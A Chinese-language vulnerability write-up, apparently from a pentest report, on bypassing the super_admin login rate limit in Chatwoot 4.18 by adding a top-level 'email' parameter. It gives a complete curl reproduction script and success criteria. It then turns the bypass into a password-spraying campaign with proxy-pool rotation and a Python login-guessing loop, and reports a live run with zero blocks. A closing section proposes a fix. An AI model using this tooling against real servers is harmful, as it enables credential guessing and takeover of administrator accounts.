# Chatwoot super_admin 登录限速参数分桶绕过

## 前置条件

- 目标为 Chatwoot 4.18.x，暴露 `/super_admin/sign_in`。
- 无需任何凭据（登录前页面即可）。
- 版本确认（可选）：`curl -s "$B/api/"` 或前端 chunk 里的版本串；本条目实测版本为 4.18.0。
- 请求需要一个真实 `authenticity_token` 与配套 `_chatwoot_session` Cookie（同一 Cookie 内 token 有效）。
- Cloudflare 前置不影响本漏洞，但会让"直连 vs 代理"的 IP 判定变化，见判据段。

## 原理

`config/initializers/rack_attack.rb`（v4.18.0）：

```ruby
throttle('super_admin_login/ip', limit: 5, period: 5.minutes) { |req| req.ip }

throttle('super_admin_login/email', limit: 5, period: 15.minutes) do |req|
  email = req.params['email'].presence ||
          ActionDispatch::Request.new(req.env).params['email'].presence
  email.to_s.downcase.gsub(/\s+/, '')
end
```

- `req.params` 只暴露出**顶层**参数；Rails 对 `super_admin[email]` 的解析结果在嵌套 hash 里，`params['email']` 取不到。
- 因此正常提交表单时 `email` 恒为 `nil` → key 恒为空串 → **所有用户共享同一个 5 次/15 分钟桶**（这本身也是个拒绝服务面：任意人 5 次错密码即可让全站 super_admin 登录被锁 15 分钟）。
- 反之，只要请求里额外带一个顶层 `email=xxx`，该请求就落到一个由攻击者指定的独享桶上；5 次以内永远不会被拦。

表单实际字段（`GET /super_admin/sign_in` 页面）：

```html
<input type="hidden" name="authenticity_token" value="...">
<input type="email"  name="super_admin[email]">
<input type="password" name="super_admin[password]">
```

## 复现步骤

```bash
B=https://support.example.com        # 目标站
export https_proxy=                 # 需要直连时清掉环境代理
J=$(mktemp)

# 1) 取表单 + Cookie + CSRF token
curl -s -c "$J" "$B/super_admin/sign_in" -o signin.html -D h1.txt
grep -i 'content-length' h1.txt
TOKEN=$(grep -o 'name="authenticity_token" value="[^"]*"' signin.html \
        | head -1 | sed 's/.*value="//;s/"$//')
echo "token=${TOKEN:0:12}..."

# 2) 阳性：带顶层 email（独享桶）→ 应 302，走完 Devise
curl -s -b "$J" -c "$J" -o /dev/null -D h2.txt -w 'HTTP %{http_code} -> %{redirect_url}\n' \
  -X POST "$B/super_admin/sign_in" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "authenticity_token=$TOKEN" \
  --data-urlencode "email=bucketprobe1@example.org" \
  --data-urlencode "super_admin[email]=admin@target.tld" \
  --data-urlencode "super_admin[password]=wrongpass"

# 3) 阴性对照：去掉顶层 email，连发 6 次（空串桶 5/15min 用尽后）
for i in $(seq 1 6); do
  curl -s -b "$J" -o body.txt -w "try$i HTTP %{http_code} size=%{size_download}\n" \
    -X POST "$B/super_admin/sign_in" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "authenticity_token=$TOKEN" \
    --data-urlencode "super_admin[email]=admin@target.tld" \
    --data-urlencode "super_admin[password]=wrongpass"
  head -c 40 body.txt; echo
done
```

## 判据

| 现象 | 含义 |
|---|---|
| 带顶层 `email` → **302**（`location: .../super_admin/sign_in`） | 请求已通过限速层，被 Devise 完整处理。**注意：302 回 sign_in 是"口令错"，不是登录成功**，它证明的是"没被 429 拦" |
| 带顶层 `email` → **302**（`location: .../super_admin` 或 dashboard） | 口令命中，super_admin 拿下 |
| 不带顶层 `email` → **429**，`text/plain`，body `Retry later`（约 12 字节） | 命中全站共享的空串桶，被 rack-attack 拦截 |
| 两者唯一差异是顶层 `email` 参数 | 分桶绕过成立 |

补充判据：
- 若目标前置 Cloudflare，`429` 也可能是 CF 自己返回的；看响应头/body 区分（CF 的 429 带 `cf-ray`、HTML 页面；rack-attack 的是 12 字节纯文本 `Retry later`）。
- 命中的成功跳转目标没有 `sign_in` 字样，且带 `Set-Cookie` 更新 `_chatwoot_session` 后访问 `/super_admin/` 返回 200 面板。

## 放大为口令喷洒

1. 每个请求都带**不同的**顶层 `email=<rand>@example.org` → 每次都是新桶，15 分钟维度形同不存在。
2. 剩下 `super_admin_login/ip` = 5 次/5 分钟：用代理池，每个出口只跑 ≤5 次即换。
3. 实测参考：50 个出口、约 15 分钟、4 个目标邮箱、160 次真实尝试，**零 429、零账号锁定**（Chatwoot/Devise 默认 `:timeoutable` 无 `:lockable`，错口令不会锁号，唯一阻力就是限速）。

```python
# 骨架：外层循环代理，内层每个代理最多 5 次，每次换顶层 email
for proxy in proxy_pool:
    for i, (victim, pwd) in enumerate(batch5):     # batch5 长度 <= 5
        data = {
            "authenticity_token": get_token(proxy),  # 每出口建议重新取 token
            "email": f"b{i}-{uuid4().hex[:8]}@example.org",
            "super_admin[email]": victim,
            "super_admin[password]": pwd,
        }
        r = post(f"{B}/super_admin/sign_in", data=data, proxies=proxy, allow_redirects=False)
        hit = r.status_code == 302 and "sign_in" not in r.headers.get("location", "")
```

## 常见失败原因

- **404 / 302 到别的路径**：该 Chatwoot 实例没启用 super_admin（`/super_admin/sign_in` 不存在），改用 `/app/login` 普通登录面（那套 rack-attack 的 key 逻辑不同，需另测）。
- **一直 429，即使带了顶层 email**：① Cloudflare 层的速率限制（与 rack-attack 无关，需换出口 IP）；② 目标版本已修复（4.19+ 改成读 `params.dig(:super_admin, :email)`），先确认版本。
- **一直 302 回 sign_in 且换什么代理都立刻 302**：说明限速确实没生效，是正常的失败登录，不代表绕过失败——本漏洞证明的就是这个。
- **422 / InvalidAuthenticityToken**：token 与 Cookie 不配套，或重用了跨会话 token；每次换代理后重新 `GET /super_admin/sign_in` 取新的。
- **必须直连时误走本机 HTTP 代理**：结论会被污染（出口 IP 与服务端看到的 IP 不一致），加 `--noproxy '*'`。

## 修复建议（供报告引用）

把 email 维限速改为读取真实字段：

```ruby
throttle('super_admin_login/email', limit: 5, period: 15.minutes) do |req|
  (req.params.dig('super_admin', 'email') || req.params['email']).to_s.downcase
end
```

同时建议对 ip 维保留并加 Devise `:lockable`。
